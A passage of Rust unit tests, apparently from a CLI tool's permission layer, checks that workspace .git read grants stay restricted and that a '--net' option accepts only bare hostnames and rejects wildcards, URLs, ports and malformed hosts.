        apply_cli_fs_grants_with(&mut c, r"\\?\C:\ws", |_: &std::path::Path| OwnGitGrant {
            read: vec!["C:/ws/.git".to_string(), r"\\?\C:\ws\.git".to_string()],
            write: Vec::new(),
        });
        match &c.fs_read {
            Scope::Only(set) => assert_eq!(set.len(), 1, "no nested root: {set:?}"),
            Scope::All => panic!("fs_read must be restricted"),
        }
    }

    /// #3089: `--net` takes a bare host — the `[tui.permissions].net` grammar
    /// minus `*` (use `--full-access` or config for every host).
    #[test]
    // GUARD: parse_net_host_accepts_bare_hosts_only
    fn parse_net_host_accepts_bare_hosts_only() {
        assert_eq!(parse_net_host("GitHub.com"), Ok("github.com".to_string()));
        assert_eq!(
            parse_net_host("api.github.com"),
            Ok("api.github.com".to_string())
        );
        assert_eq!(parse_net_host("192.0.2.5"), Ok("192.0.2.5".to_string()));
        for bad in [
            "",
            "*",
            "*.github.com",
            "https://github.com",
            "github.com/x",
            "github.com:443",
            ".github.com",
            "github..com",
            "git hub.com",
            "github.com,doi.org",
        ] {
            assert!(parse_net_host(bad).is_err(), "{bad:?} must be rejected");
        }
    }
}

// Model: gpt-6.3-astra | Harness: Codex CLI | Operator: Shawn Hartsock | Time: 11:14 EST | Date: 2026-12-26
